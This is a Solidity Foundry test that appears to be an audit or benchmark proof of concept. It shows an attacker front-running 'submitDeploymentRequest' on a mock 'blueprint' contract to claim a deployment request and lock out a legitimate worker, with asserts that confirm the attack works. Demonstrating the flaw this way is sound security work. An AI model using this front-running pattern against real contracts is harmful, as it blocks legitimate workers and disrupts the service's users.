// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L03_r1 is ExhibitHarness {
    address constant VICTIM = address(0xCAFE);
    address constant ATTACKER = address(0xBEEF);
    address constant LEGIT_WORKER = address(0x1234);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();

        bytes32 pid1 = bytes32(uint256(0x1111));
        bytes32 pid2 = bytes32(uint256(0x2222));
        bytes32 req1 = _createAgent(pid1);
        bytes32 req2 = _createAgent(pid2);

        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "legit worker could not claim before attack");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);
        (, address deployWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(deployWorker, ATTACKER, "attacker did not claim request");

        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "operation still works");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1);

        mockToken.mint(VICTIM, 100);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(bytes32 pid) private returns (bytes32) {
        vm.prank(VICTIM);
        return blueprint.createAgentWithToken(
            pid,
            "proposal",
            address(0),
            "server",
            address(mockToken)
        );
    }
}
